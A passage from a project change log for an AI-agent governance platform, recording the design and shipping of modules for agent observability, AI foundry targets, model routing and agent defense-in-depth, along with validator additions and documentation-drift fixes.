all four OPP-0027 satellites shipped.** The full validator chain (20) passes; the new
module is predict-clean on the harness (not activated). One paired distillation
observation in `docs/knowledge/shared-observations.md`.

**Cluster status:** the frontier-agent posture (OPP-0027) is realized end-to-end across
`agent-observability` (PRD-0014), `ai-foundry-target` (PRD-0028),
`intelligent-model-routing` (PRD-0029), and `agent-defense-in-depth` (PRD-0030). Remaining
cluster work is the per-module **v2 enforcement** follow-ups (each a future OPP).

## 2026-06-28 — PRD-0029 implementation: `architectures/intelligent-model-routing` shipped (OPP-0030 accepted)

Implemented the third frontier-agent-cluster satellite (anchor OPP-0027). Shipped the
opt-in **`architectures/intelligent-model-routing`** module + `README.md` and a new
`templates/architecture/model-routing.md` template (joining the existing
`templates/architecture/` subdir, so no new list-completeness row). The module declares
a project's **task→model routing table** (structured `task · model · rationale ·
constraints`), the routing criteria (capability / cost / privacy / regulatory /
deployment-context), a **free-form** providers-in-scope list (an enum was rejected — the
provider landscape keeps expanding), and the foundry-routing seams. `model-routing.md`
required; `model-routing-rationale.md` optional. Like its siblings, **v1 is declarative —
no companion rule, no validator** (a `validate-model-routing.sh` is the v2 follow-up).

This **closes the deferred-dependency loop**: the module owns the `model-routing.md`
that the shipped `ai-foundry-target` lists as optional. Notably, shipping the owner did
**not** flip foundry-target's optional→required — that would be a breaking change for
existing consumers and is a separate, version-gated change-class (§ 7). The loop closes
in capability (the artifact now has an owning module + template) without closing in
enforcement.

Propagation: SUMMARY architectures list, root README module table + tree,
`templates/README.md` (new **Model Routing** subsection), `harness-onboarding` SKILL, and
the catalog-count prose sites (modules 50→51, all 59→60, templates 95→96). **OPP-0030**
flipped `exploring` → `accepted`; the roadmap records model-routing as the third shipped
satellite. The full validator chain (20) passes; the new module is predict-clean on the
harness (not activated). One paired distillation observation in
`docs/knowledge/shared-observations.md`.

## 2026-06-27 — PRD-0029 + PRD-0030 design pass: the frontier-agent cluster's design surface is complete

Authored the two remaining frontier-agent-cluster satellite **design contracts** in one
pass (design-only per § 9 — modules + templates ship in later implementation PRs):

- **PRD-0029** ratifies **`architectures/intelligent-model-routing`** (OPP-0030) — a
  declarative module declaring a project's task→model routing table (structured markdown,
  free-form provider list with a suggested set), routing criteria
  (capability/cost/privacy/regulatory/deployment-context), and foundry-routing seams.
  Required artifact `docs/architecture/model-routing.md`; `model-routing-rationale.md`
  optional. It **closes the deferred-dependency loop** — this module owns the
  `model-routing.md` that the shipped `ai-foundry-target` lists as optional.
- **PRD-0030** ratifies **`architectures/agent-defense-in-depth`** (OPP-0031) — Microsoft's
  four patterns (agents-as-microservices, least-permissions, human-in-the-loop, agent
  identity) as a single artifact with four named sections, plus an optional
  `append-only-action-log.md` that is required-by-convention (review gate) when any
  autonomous action is declared. Composes with OPP-0022 (healthcare overlay) and is
  orthogonal to the OPP-0006 trust-tier model.

Both are **declarative v1** mirroring the shipped siblings (`agent-observability`,
`ai-foundry-target`): no companion rule, no validator. The notable ratification judgment:
each OPP *proposed* a companion rule, but both were **deferred to v2** — the shipped
siblings are declarative-v1 (enforcing v1 would break cluster consistency) and a
declarative architecture overlay has no fixed consumer code path to anchor a companion
rule's `triggerPaths` on. Both new templates reuse **existing** subdirs
(`templates/architecture/`, `templates/security/`), so no new list-completeness rows.

Propagation: `docs/README.md` PRD index (two rows) + OPP index (OPP-0030 / OPP-0031
`proposed` → `exploring`); the two OPP files flipped with Last-Updated notes; the roadmap
satellite line records both as designed-not-built. One paired distillation observation in
`docs/knowledge/shared-observations.md`. No catalog-count change (design-only). OPP-0030 /
OPP-0031 flip `accepted` at their respective implementation-merges.

## 2026-06-27 — PRD-0028 implementation: `architectures/ai-foundry-target` shipped (OPP-0028 accepted)

Implemented the second frontier-agent-cluster satellite (anchor OPP-0027). Shipped the
opt-in **`architectures/ai-foundry-target`** module + `README.md` and a new
`templates/architecture/foundry-targets.md` template. The module declares which
enterprise AI foundries a project is built to drop into — the web-verified enum
`azure-ai-foundry` / `nvidia-ai-foundry` / `palantir-aip` / `aws-bedrock-agentcore` /
`google-vertex-agent-engine` / `custom`, carried **in the artifact** (not as a
`module.yaml` field) — plus the three portable, foundry-agnostic evidence axes
(OpenTelemetry GenAI trace conformance, a portable eval suite, an open-protocol
routing/MCP/A2A seam).

Per the **deferred-dependency model**, it requires `foundry-targets.md` +
`docs/observability/trace-contract.md` (reused from the shipped `agent-observability`
sibling, OPP-0029) and lists `docs/architecture/model-routing.md` as **optional** until
its owning module (`architectures/intelligent-model-routing`, OPP-0030) ships. Like its
sibling, **v1 is declarative — no companion rule, no validator** (a
`validate-foundry-target.sh` plus companion rule is the v2 follow-up).

Propagation: SUMMARY architectures list, root README module table + tree,
`templates/README.md` (new **Foundry Target** subsection + list-completeness row),
`harness-onboarding` SKILL, and the catalog-count prose sites (modules 49 to 50, all
58 to 59, templates 94 to 95). **OPP-0028** flipped `exploring` to `accepted` and the
roadmap satellite line `designed` to `shipped`. The full validator chain (20) passes;
the new module is predict-clean on the harness (not activated). One paired distillation
observation recorded in `docs/knowledge/shared-observations.md`.

## 2026-06-27 — GitBook doc-watch sweep: front-door drift found + fixed (routine maintenance)

A three-agent audit of the GitBook documentation after the #135–#148 governance wave
found **real drift in the validator-blind prose surfaces** (findings verified against
disk — two agents disagreed; the disk was authoritative):

- `SUMMARY.md` validator section read "eighteen validator scripts" and listed only 17
  (missing `lane-integrity` / `publication-boundary` / `module-stability`) — corrected
  to twenty + the three added.
- `docs/roadmap.md` was stuck at v0.5.0 (Updated 2026-05-25): canonical-position
  (shipped) and trust-tier (shipped) were still listed "PRD Proposed; ready to pick
  up." Corrected the status lines, added a **Shipped since v0.5.0** record, and flagged
  the release-version re-tagging as a maintainer task (not invented here).
- TOC nav gaps: the canonical `docs/operating-principles.md` and
  `work-package-worktree-runbook.md` were unreachable from `SUMMARY.md` — both added.

Verified clean (no action): doc-references (no GitBook-fragile links), the README
indexes (current through PRD-0028 / OPP-0050 / ADR-0019), diagram captions, and the
catalog counts. The watch entry is recorded in `docs/doc-watch-log.md`. Lesson logged
there: enumerated-prose surfaces (the SUMMARY validator list, the roadmap narrative)
drift silently because they sit in no count/list assertion table — the periodic
doc-watch is what catches them, and should re-read them explicitly after any
≥ 2-validator wave.

## 2026-06-27 — PRD-0028: AI foundry target awareness (OPP-0028, design-only)

Continued the frontier-agent cluster. Filed **PRD-0028** ratifying OPP-0028's v1 —
an opt-in `architectures/ai-foundry-target` module declaring which enterprise AI
foundries a project targets and the portable evidence per foundry. It mirrors the
just-shipped `agent-observability` sibling: declarative v1, no companion
rule/validator (enforcement is v2).

Two agents did the groundwork (one web-verified the foundry landscape, one mapped
the build) and — as with PRD-0014 — the build-map agent's *facts* needed
verification: its template counts were garbled (it claimed 100/101; the real count
is 94 → 95). The web research was reliable and load-bearing: Microsoft rebranded
Azure AI Foundry → "Microsoft Foundry"; AWS Bedrock AgentCore (GA 2025-10) is the
most-portable target and Palantir AIP the least; the `create_agent`/`invoke_agent`
OTel spans are the cross-foundry conformance anchor.

Key design resolutions: the `foundries` enum lives **in the `foundry-targets.md`
artifact** (frontmatter), not as a `module.yaml` field (the schema rejects arbitrary
fields); v1 requires `foundry-targets.md` + `trace-contract.md` (reusing OPP-0029's
shipped artifact), with `model-routing.md` **optional** until OPP-0030 ships — a
deferred-dependency model that unblocks v1 without building OPP-0030 first. v1 enum:
`azure-ai-foundry`, `nvidia-ai-foundry`, `palantir-aip`, `aws-bedrock-agentcore`,
`google-vertex-agent-engine`, `custom`.

Design-only per § 9 — a separate PR implements. OPP-0028 promoted `proposed →
exploring` (flips `accepted` at implementation-merge).

Distillation (PRD-0004): paired shared-observations entry (a satellite module's
cross-module artifact dependency is resolved by requiring the *shipped* artifact and
making the *unbuilt* one optional — the deferred-dependency model lets a cluster
build incrementally without a strict dependency chain).

## 2026-06-27 — Implement PRD-0014: `architectures/agent-observability` (OPP-0029)

Shipped the agent-observability v1 — a new opt-in `architectures/agent-observability`
module declaring a project's OpenTelemetry multi-agent **trace contract** via two
required-artifact templates, with no v1 enforcement (the trace-contract-update
companion rule + `validate-trace-contract.sh` are the v2 follow-up).

- **Module** `platform/profiles/architectures/agent-observability/{module.yaml,README.md}`
  — `type: architecture`, `stability: beta`, `dependsOn: [kernel/base]`,
  requiredArtifacts `docs/observability/{trace-contract.md,exporters.md}`, **no
  companion rules in v1** (deferred per the PRD).
- **Templates** `platform/templates/observability/{trace-contract.md,exporters.md}`,
  grounded in the **current** OTel GenAI semantic conventions (web-verified
  2026-06-27): the conventions are still Development/Experimental and now live in
  `open-telemetry/semantic-conventions-genai`; the template pins a version and flags
  the live churn (`gen_ai.system`→`gen_ai.provider.name`,
  `gen_ai.prompt`→`gen_ai.input.messages`) and the privacy-sensitive, opt-in nature
  of content attributes (pairs with `management/privacy-by-design`).
- Propagation: SUMMARY, harness-onboarding catalog, templates/README, root README
  table + tree. Counts: modules_profiles 48→49, modules_all 57→58, templates 92→94.
- **OPP-0029 flips `exploring → accepted`** (FR-001..FR-011 met).

Method note: two agents did the groundwork (one web-verified the OTel conventions,
one mapped the build) — but the build-map agent invented module details that
contradicted the PRD (companion rules the PRD defers, three wrongly-named templates).
Followed the PRD over the agent; the OTel research and the propagation/count map were
the reliable parts. Verify agent output against the source of truth.

Distillation (PRD-0004): paired shared-observations entry (web-grounding a
fast-moving external standard at impl time beats copying a months-old draft pin;
agent output must be checked against the PRD, not trusted wholesale).

## 2026-06-27 — Finalize + accept PRD-0014 (agent observability)

Picked OPP-0029 (agent observability) as the next thread and finalized its
month-old drafted PRD. Less drift than PRD-0007 — the ADR-0013 reference is correct
(it really is the visual-program ADR) and the catalog counts were relative — but
three real corrections: `type: architectures` → **`architecture`** (the family dir
is plural, the `type` value singular), validator count **8 → 20**, and the deferred
*rationale-expansion* operating-principle promotion retargeted **§ 9 → § 13**
(§ 9 is now "Split Design from Implementation"). One new requirement that *postdates*
the PRD: the new `architectures/agent-observability` module must declare
**`stability: beta`** — a field `validate-module-stability.sh` (PRD-0027, shipped
2026-06-26) now enforces on every module. A nice demonstration that yesterday's
stability validator already governs tomorrow's modules.

The core design is unchanged: an opt-in `architectures/agent-observability` module
declaring an OTel multi-agent trace contract via two required-artifact templates
(`trace-contract.md`, `exporters.md`), with no v1 enforcement (the
trace-contract-update companion rule + a `validate-trace-contract.sh` are the v2
follow-up). FR-012's Mermaid diagram stays Should-Have / deferred (no new diagram in
v1). The OTel semantic-conventions version pin is re-verified at implementation.

Design-only per § 9 — a separate PR implements the module. OPP-0029 stays
`exploring` (flips to `accepted` at implementation-merge per the PRD's acceptance
criteria).

Distillation (PRD-0004): paired shared-observations entry (a freshly-shipped
always-on structural validator immediately constrains the next module's PRD — the
finalization had to add a `stability` requirement the draft couldn't have known).

## 2026-06-26 — Implement PRD-0027: `validate-module-stability.sh` + 57-module backfill (OPP-0050)

Shipped module stability tiers end-to-end. `validate-module-stability.sh` is an
always-on structural validator (like `validate-list-completeness`) that asserts
every `module.yaml` declares `stability: {experimental | beta | stable}` — presence
and enum membership only, never the correctness of the judgment.

Backfilled all **57** modules against the rubric:

- **stable (10):** the harness-dogfooded core — `kernel/base`, agents
  `base`/`generic-llm`/`openclaw`/`claude-code`, `delivery/internal-platform`,
  management `project-standard`/`product-lite`/`knowledge-capture`/`opportunity-capture`.
- **experimental (2):** `stacks/coffeescript`, `domains/agentic-interfaces` (niche / R&D).
- **beta (45):** everything else — shipped and complete, but thin enforcement or no
  real consumer instance yet (honest for an alpha platform; an inflated `stable` is
  worse than an accurate `beta`).

Wired always-on (kernel/base validators, `harness.yml`, `AGENTS.md`,
`harness-governance` chain + signature note, `validators/README.md`, root `README.md`
table; validator count 19 → 20). Rubric documented in `extending-the-harness.md` +
the validator `--help`. Onboarding catalog surfaces stability + an honest
stack-parity note (`stacks/` is 3/4 JS-family). Operating-principle § 10 gains a
bullet: stability is § 10's classify-before-enforcing applied at the module level —
a third axis, independent of trust tier (risk) and the Enforced/Half-enforced/
Asserted-only ladder (per-claim enforcement). Integration tests: 180 runs, 0 failures.
**OPP-0050 complete** (accepted at PRD-0027; implementation now merged).

Distillation (PRD-0004): the § 10 bullet + a paired shared-observations entry
(an always-on structural validator is self-forcing — it cannot ship without the
backfill that satisfies it).

## 2026-06-26 — PRD-0027: module stability tiers (OPP-0050 wedge, design-only)

Filed **PRD-0027** ratifying OPP-0050's v1 — a per-module
`stability: {experimental | beta | stable}` field plus an **always-on, structural**
`validate-module-stability.sh` that enumerates every `module.yaml` and blocks any
that omits `stability` or declares a value outside the enum. Because it runs against
the harness's own 57 modules (not predict-clean — it is a catalog check like
`validate-list-completeness`), the implementing PR **backfills all 57 modules**
against a coarse three-tier rubric (stable = shipped + enforced + dogfooded/founded;
beta = shipped, thin enforcement or no consumer yet; experimental = scaffold /
niche). The validator checks presence + enum only, never the correctness of the
judgment — honesty is an authoring act, as § 10 classification is.

Stability is a **third axis, independent** of trust tier (risk) and § 10 (per-claim
enforcement). Flipped OPP-0050 `proposed → accepted`. Design-only per § 9; deferred:
behavior-gating on `experimental`, a `deprecated` value + lifecycle policy, and the
stack build-out (separate change-classes).

Distillation (PRD-0004): paired shared-observations entry (an always-on structural
validator forces its own backfill — the harness's own modules must all comply, so
v1 cannot ship the field without populating it everywhere).

## 2026-06-26 — OPP-0050: module stability tiers & parity normalization (filed, proposed)

Evaluated an external (ChatGPT-lane) leadership review of the platform against the
actual repo. Most of it was already solved — required module metadata is uniform
(6 fields in 57/57 module.yaml), compatibility declarations exist (`dependsOn` +
`conflictsWith`), composition is governed (§ 12 + `validate-module-graph`), and a
new-module-justification gate exists (the § 12 inclusion test). Recorded the verdict
honestly: the review was a generic outside-in template, ~70% already-built.

Filed **OPP-0050** as the one structural gap that survived the audit: the catalog
has **no module-readiness signal** (`stability`/`maturity` in **0/57** modules).
Trust tier answers *risk* and § 10 answers *per-claim enforcement* — neither is
readiness. The OPP proposes a per-module `stability: {experimental | beta | stable}`
field, a rubric-driven backfill across all 57 modules, an enum-presence validator,
and an honest stack-parity note (`stacks/` is 3/4 JS-family). It extends § 10's
honesty doctrine from *claims* to *modules*. Design-only per § 9; deferred:
behavior-gating, deprecation/lifecycle policy, stack build-out (separate
change-classes). Also corrected the now-stale OPP-0007 candidate-index line (it read
"exploring/in-flight"; OPP-0007 shipped earlier today) — a fitting instance of the
design-artifact-staleness class.

Distillation (PRD-0004): paired shared-observations entry (evaluate outside-in
reviews against the controls that actually exist; module stability is a third,
independent axis from trust tier and § 10).

## 2026-06-26 — Implement PRD-0007: `management/canonical-position` overlay (OPP-0007)

Shipped the canonical-position v1 the finalized PRD designed — a new opt-in
management overlay giving a project a single ratified strategic north-star every
strategy-shaped artifact must cite, revised only via a paired review-artifact.

- **Module** `platform/profiles/management/canonical-position/{module.yaml,README.md}`
  — `dependsOn: [kernel/base, project-standard]`, requiredArtifact
  `docs/canonical-position.md`, optionalArtifact `docs/reviews/`, two companion
  rules (citation + ratification), `validate-required-artifacts` +
  `validate-companions`.
- **Templates** `platform/templates/canonical-position/{canonical-position.md,review.md}`
  — adaptive north-star sections + the review-artifact type.
- **Citation rule** — strategy-shaped artifacts (requirements/release-intent/
  mvp-scope/problem-statement, `docs/discovery/`, `OPP-*`, partnerships/gtm) must
  touch `docs/canonical-position.md` in the same PR (path-only satisfier at v1).
- **Ratification rule** — editing `docs/canonical-position.md` requires a paired
  `docs/reviews/REVIEW-*.md`; the kernel-base rule supplies the change-log pairing.
- Propagation: SUMMARY, harness-onboarding catalog, discovery-to-composition
  rubric, templates/README, root README module table + tree. Counts:
  `modules_profiles` 47→48, `modules_all` 56→57, templates 90→92.

Opt-in / predict-clean: auto-harness does **not** activate the module, so its
companion rules never fire on the harness's own PRs. Two implementation
reconciliations of the finalized PRD: module id is bare (`canonical-position`, not
`management/canonical-position`) per convention, and templates live under the
concern-named `templates/canonical-position/` (there is no type-grouped
`templates/management/` subdir in the catalog). **OPP-0007 flips
`exploring → accepted`** — its acceptance criteria are now met.

Distillation (PRD-0004): paired shared-observations entry (the staleness-pressure
gap canonical-position closes, and the dependsOn/id convention reconciliation).

## 2026-06-26 — Finalize + accept PRD-0007 (canonical-position artifact)

Picked OPP-0007 (canonical-position) as the next backlog thread and finalized its
month-old drafted PRD. Reviewing PRD-0007 (drafted 2026-05-24) against current
`main` surfaced substantial drift: it cited "8 validators" (now 19), stale catalog
counts (`modules_profiles` 26→27 / templates 56→58 vs. the real 47 / 90), an
anticipated "Diagram 10" and "ADR-0013" that were both reassigned, and a stale
v0.6.0/v0.7.0 sequencing (both already shipped).

The core design is sound and unchanged — a `management/canonical-position` overlay
that depends on `project-standard`, with citation + ratification companion rules
and a review-artifact type. Reconciled the drift and accepted PRD-0007 as the v1
design contract (v1.1). **FR-006 split out**: the three orthogonal
"reconciliation-load" patterns it bundled (Observation E) no longer ship with
canonical-position — § 9 is now *"Split Design from Implementation"*, and bundling
an unrelated operating-principle promotion violates § 7 (Align File Boundaries with
Change-Class Boundaries). They move to a separate follow-up (a future § 13).

Design-only per § 9 — a separate PR implements the module + templates + rules.
OPP-0007 stays `exploring` (flips to `accepted` at implementation-merge per the
PRD's acceptance criteria).

## 2026-06-25 — Implement PRD-0026: `validate-publication-boundary.sh` (OPP-0048)

Shipped the always-on, kernel-level publication-boundary gate the PRD designed.
`validate-publication-boundary.sh` enumerates git-tracked files (default), staged
files (`--staged`, for a pre-commit hook), or explicit paths (`--scan-file`, a
no-git test seam) and exits 1 if any declares a `do-not-publish` marker — a YAML
frontmatter key or an `<!-- do-not-publish: true -->` HTML-comment sentinel,
matched only at line start so a mid-sentence mention does not trip. Path regexes
in `.publication-boundary-ignore` exempt the files that legitimately discuss the
marker (the validator, the template, the PRD, OPP-0048).

Wired always-on (not module-gated): `kernel/base` validators list, `harness.yml`
CI, `AGENTS.md` run-order, the `harness-governance` chain + signature note,
`platform/validators/README.md`, and the root `README.md` table. Validator count
18 → 19 and template count 89 → 90 (the new `templates/governance/` subdir +
`do-not-publish-marker.md`) reconciled at every documented site; integration tests
added (`TestValidatePublicationBoundary` + the help-coverage entry).

**The live forcing case is now protected:** the parked Digital-Twin seed brief
carries the marker locally and stays untracked, so CI passes today; the instant it
is staged or committed, the gate fails. Operating-principle § 5 (Self-Governance)
now names the publication boundary as the harness turning its own
declare-then-enforce contract on itself — which also satisfies the AGENTS.md
governance-entrypoint companion and the `kernel/base` module distillation.

This closes OPP-0048 mechanism 1. Mechanism 2 (configurable content-denylist
scan-scope) remains the named phase-2 follow-up.

## 2026-06-24 — PRD-0026: publication-boundary marker (OPP-0048 wedge, design-only)

Backlog triage (three independent ranking passes over the 19 open OPPs) converged
on **OPP-0048** as the highest risk × readiness item — the only open opportunity
with a live, daily-compounding, irreversible failure mode (a public repo parks an
untracked private brief guarded only by `git add` discipline across a
shared-identity multi-agent workspace).

Filed **PRD-0026** ratifying OPP-0048's **thin wedge** (mechanism 1): an always-on,
kernel-level `validate-publication-boundary.sh` that fails CI / pre-commit if any
**git-tracked** file declares a `do-not-publish` marker. The check needs no name
corpus — it protects a file by declared intent and is invisible while the file
stays untracked. Flipped OPP-0048 `proposed` → `accepted`; carried mechanism 2
(configurable content-denylist scan-scope) forward as a named phase-2 follow-up.

Design-only per § 9 — the implementing PR ships the validator + ignore-file +
template + always-on wiring + the 18 → 19 validator-count bump + tests, and applies
the marker to the parked brief (a local edit; the brief stays untracked). Key
design fact: a directory-glob rule is wrong because **ten already-tracked,
published specs coexist with the one untracked unpublishable brief** in
`docs/superpowers/specs/` — publication intent is a per-file property.

Distillation (PRD-0004): paired shared-observations entry (publish-time gate =
inverse of `requiredArtifacts`; on-disk reality disproved the dir-glob design).

## 2026-06-24 — Deep-governance-vertical authoring playbook (OPP-0049 Phase 3)

Shipped the step-by-step authoring playbook that operating-principle § 12
forward-references: `platform/workflow/deep-governance-vertical-authoring.md`. It
turns the § 12 doctrine into procedure — a Step 0 inclusion-test gate, six build
steps (one per skeleton ingredient), a worked-examples matrix mapping each
ingredient to a real on-disk artifact per vertical, the composition-shape and
dual-spine decisions, a catalog-wide propagation checklist, and a definition of
done. Flipped OPP-0049 Phase 3 → done (only Phase 4, the deferred meta-template,
remains) and propagated the workflow count 22 → 23 across `how-to-read.md` (two
sites), `diagrams.md`, `cover-back.svg`, and the SUMMARY row.

**Corrected § 12 in the same pass.** Authoring the matrix *from disk* surfaced
that § 12's "built six" was an overstatement: cybersec is **designed, not built**
(PRD-0022 `Proposed`; no `domains/cybersec-*` module or
`validate-engagement-charter.sh` on disk). § 12 now reads **five built + one
designed (cybersec)**, which still clears the § 9 three-instance bar. The drift
was prose-only — every catalog-count and list-completeness validator passed
because cybersec was never counted as a module.

## 2026-06-21 — Operating-principle § 12: deep governance verticals (OPP-0049 Phase 2)

Promoted the six-times-proven deep-governance-vertical authoring skeleton to a new
**operating-principle § 12** — the doctrine that codifies the six ingredients
(neutral core + forcing artifact + bias guardrail + decomposition + composition
shape + predict-clean validator), the three composition shapes, the
domains-vs-overlays dual-spine divergence, and the **inclusion test** (with
`management/work-package` as the canonical negative case). Resolves the dangling
forward reference in § 11. This is OPP-0049 Phase 2; flipped OPP-0049 `proposed` →
`accepted` and reconciled its `docs/README.md` + `candidates.md` index entries.
Half-day section impl, no separate PRD, mirroring the OPP-0037 → § 10 promotion.
The OPP-0049 status flip fires the PRD-0004 distillation rule — satisfied by the
§ 12 section itself (a new operating-principles entry is a valid distillation
destination); this change-log entry is the opportunity-capture audit-trail
satisfier. Phase 3 (the `deep-governance-vertical-authoring.md` playbook) and
Phase 4 (meta-template, deferred) remain open. Reviewer: @unclenate.

## 2026-06-20 — OPP-0049: deep-governance-vertical authoring-pattern harvest (filed, proposed)

Filed the design-only OPP that harvests the harness's six-times-proven
deep-governance-vertical authoring skeleton — jurisdiction-neutral core + a
single forcing artifact + a default-deny bias guardrail + single-concern
decomposition + one of three composition shapes (intra-family / domain×overlay /
cross-family bridge) + a predict-clean module-gated validator — into a committed
promotion plan: a §12 operating principle (Phase 2), a
`deep-governance-vertical-authoring.md` playbook (Phase 3), and a deferred
meta-template (Phase 4). The pattern is proven across four domain families
(healthcare, AEC, cybersec, geospatial) and two cross-cutting overlays (privacy,
digital-twin), doubling the §9 three-instance bar; the OPP scopes the codified
pattern to the superclass "deep governance vertical" (domains **and** overlays)
and names the inclusion test (neutral-core + forcing-artifact + standards-anchor)
that separates it from a thin overlay like work-package. Resolves the dangling
forward reference in `operating-principles.md` §11. Status: proposed (design-only
per §9; no PRD required until the §12 phase). Audit-trail satisfier for the
opportunity-capture companion rule + the PRD-0004 distillation entry in
shared-observations.md. Reviewer: @unclenate.

## 2026-06-19 — PRD-0013 implementation: session-shape workflow doc + review-trigger taxonomy

Implemented the accepted, workflow-doc-only PRD-0013 (origin OPP-0032). Shipped
`platform/workflow/session-shape.md` — the umbrella taxonomy peer to
`cycle-end-distillation.md`: the seven session-boundary checkpoints, the six
trigger-classes (PR-/session-/time-/count-/audit-/external-event-boundary), the
positive baseline of currently-fired reviews, and the FR-004 audit of
declared-but-unfired reviews (operating-principles promotion scan, second-pass
onboarding, back-pressure audit, periodic §10 doctrine audit, candidate-stub
promotion-criterion gate) — each with a `file:line` citation, a trigger-class
classification, and an advisory follow-up sequencing. Flipped OPP-0032
`exploring` → `accepted` and PRD-0013 `Proposed` → `Accepted`; reconciled their
`docs/README.md` index rows in the same PR. Per § 9 / § 7 the doc is design-only:
no new companion rule, validator, or schema — per-rule machinery for each unfired
review stays deferred to follow-up OPPs. The small checkpoint diagram lives inside
the workflow doc (not the architecture-diagram catalog), so the diagram count is
unchanged; workflow count 21→22. The OPP-0032 edit fires the PRD-0004 distillation
rule — satisfied by a shared-observations entry (all fired reviews are PR-boundary;
every unfired review wants one of the five trigger-classes the harness never
built). Reviewer: @unclenate.

## 2026-06-19 — PRD-0025 implementation: `management/work-package` lane contract (Phase 2)

Implemented the accepted, design-only PRD-0025 (origin OPP-0046). Shipped the
`management/work-package` module (`module.yaml` + `README.md`), the
`validate-lane-integrity.sh` validator (chain 17→18), the work-package lane
template, the idempotent worktree runbook, a sample composition
(`work-package-lane.yaml`), and architecture diagram #16 — with full catalog-count
and enumeration propagation across SUMMARY/README/HARNESS/onboarding-skill/
discovery-to-composition/templates-and-compositions indexes. The module is
**default-off and not activated by the harness**, so `validate-lane-integrity.sh`
is predict-clean (a no-op on the harness's own CI), mirroring the digital-twin
module-gated validators. v1 governs **scope** (the lane: `allowedFiles` /
`readOnlyFiles` / `prMode` / `requiredChecks`); the economic contract
(`tokenBudget` + delivery-cost record, OPP-0047) remains the module's deferred v2
phase. The new `module.yaml` fires the PRD-0004 distillation rule — satisfied by a
shared-observations entry (the diff-source/diff-checker split that keeps the
lane-vs-diff validator fixture-testable without a live branch). Reviewer:
@unclenate.

## 2026-06-19 — Index/source status reconciliation (routine maintenance)

Mechanical status-accuracy pass, no governance decision. `validate-list-completeness.sh`
enforces that every OPP/PRD has a `docs/README.md` index row but not that the row's
**status column** matches the source file, so statuses drift silently each delivery
wave. Swept every OPP/PRD/ADR index row against its source `**Status:**` line and
reconciled the mismatches: eight `docs/README.md` OPP rows that lagged their files
(OPP-0006/0023/0033/0034/0036/0037/0045 → `accepted`; OPP-0001 → `proposed`, the index
had been wrong-ahead), and one reverse case where the source file lagged — `PRD-0003`
(`opportunity-capture`) had shipped and gone active (ADR-0004 Accepted, module in
`harness.manifest.yaml`) but its own status line still read `Proposed`; flipped the file
to `Accepted` to match the index. Source `**Status:**` lines are canonical for the OPP
rows; the PRD-0003 index entry was canonical for that file. No OPP/ADR/module bodies were
touched, so no distillation trigger fires. Reviewer: @unclenate.

## 2026-06-17 — OPP-0048: redaction-scope & publication-boundary hardening (filed, proposed)

Filed the OPP-0036 follow-up after the 2026-06-17 GitBook / documentation pass
re-confirmed a live coverage gap: this public repo parks **untracked** private
design material under `docs/superpowers/specs/` (excluded from both the
placeholder validator and markdownlint), and `validate-knowledge-redaction.sh`
scans only the two knowledge files against a hardcoded denylist — so the
standing "do-not-publish" decision on the parked Digital Twin seed brief is
guarded by nothing machine-checkable. OPP-0048 proposes a file-level
`do-not-publish` blocking marker (needs no name corpus) plus a configurable
wider-scope extension of the OPP-0036 scanner. Status: proposed (design-only per
§ 9; the promoting PR carries the PRD). Audit-trail satisfier for the
knowledge-capture + opportunity-capture companion rules fired by the new OPP and
the shared-observations distillation entry. Reviewer: @unclenate.

## 2026-06-17 — GitBook TOC + front-door enumeration sync (routine maintenance)

Mechanical documentation-accuracy pass, no governance decision. The GitBook
`SUMMARY.md` had drifted four delivery waves behind shipped reality — it is not
in `validate-list-completeness`'s coverage set, so its OPP/PRD/ADR rows,
compositions, and template families fell silently out of date. Synced
`SUMMARY.md` (added ADR-0019, PRD-0022..0025, OPP-0043..0047, four deep-domain
starter compositions, and six missing template families), completed the
`README.md` platform-structure tree comments and its agent list (added Codex),
and corrected the `HARNESS.md` diagram-topic prose (claimed "fifteen" but
enumerated only fourteen — added the geospatial domain-family composition).
The `HARNESS.md` touch trips the `kernel/base` governance-entrypoint companion;
this entry is the routine-maintenance satisfier (no ADR/PRD warranted — the edit
adds no decision, only restores accuracy). Reviewer: @unclenate.

## 2026-06-15 — PRD-0025: promote OPP-0046 lane wedge (`management/work-package`)

Promoted the unanimous #1 elevation from the four-agent backlog retrospective.
PRD-0025 (Work-Package Lane Contract) ratifies a thin wedge — a machine-readable
lane schema (`allowedFiles` / `requiredChecks` / `forbiddenCommands` / `prMode`), a
module-gated `validate-lane-integrity.sh` that lints a branch's diff against its
declared lane, an idempotent worktree runbook, and a conflict-protocol onboarding
rule — as a new `management/work-package` module. Design-only per § 9; the
implementing PR builds it. Resolves the combine-vs-sequence fork as **"one home,
staged depth":** v1 governs scope (the lane); the economic contract (OPP-0047)
folds in as the module's deferred v2 phase (lane = scope, cost = economics).
OPP-0046 → accepted (partial promotion), applying the status-flip-in-the-promoting-PR
discipline distilled in the hygiene pass.

## 2026-06-15 — OPP/PRD backlog status reconciliation

Reconciled backlog records that had drifted from shipped reality (status is prose,
not validator-enforced, so it lags after each implementation wave). Flipped six OPPs
from proposed/exploring to accepted — OPP-0006 (trust-tier, Wave 5.1), OPP-0033
(skill-content, Wave 5.2), OPP-0034 (sensitive-paths, Wave 5.3), OPP-0036
(knowledge-redaction, Wave 5.5), OPP-0037 (classify-before-enforcing → §10), and
OPP-0045 (geospatial, **accepted — partial promotion**, siblings still proposed) —
plus their stale implementation PRDs PRD-0006 and PRD-0015. Updated `candidates.md`
annotations to match. Each flip was verified against disk (validator present / §10
present / modules on `main`). PRD-0003 and PRD-0022 were left unchanged pending a
maintainer call on the design-only / superseded status convention. The structural
learning — un-validated status drifts, so the flip belongs in the implementing-PR
checklist — is captured as a distillation observation and as live evidence for a
backlog-review cadence (OPP-0032). Surfaced during a four-agent backlog retrospective.

## 2026-06-15 — OPP-0047: delivery-cost & unit-economics governance (+ research brief)

Captured a new opportunity — governing the **token cost of agentic delivery** (what
it costs to build a unit of code) as evidence for **build-vs-buy** decisions:
**OPP-0047 (Delivery-Cost & Unit-Economics Governance)**, status `proposed`, plus a
web-grounded research brief scoping the agenda (baselines, scope→spend prediction,
dispatch-cost optimization). A new economics axis beside quality/safety; it governs
the record / budget / cite-the-evidence contract (not the token extraction, which
is a runtime/CI concern) and composes with OPP-0046 (the work-package lane as the
unit of delivery). No promotion yet; a PRD would follow.

## 2026-06-15 — OPP-0046: triage #121 + #122 into one opportunity

Triaged two field reports from live multi-agent cycles — issue #121
(machine-readable work-package lane contracts + cross-agent conflict protocol,
from Codex) and issue #122 (inter-agent variance in parallel fullstack execution)
— into a single opportunity record, **OPP-0046 (Parallel Multi-Agent Work-Package
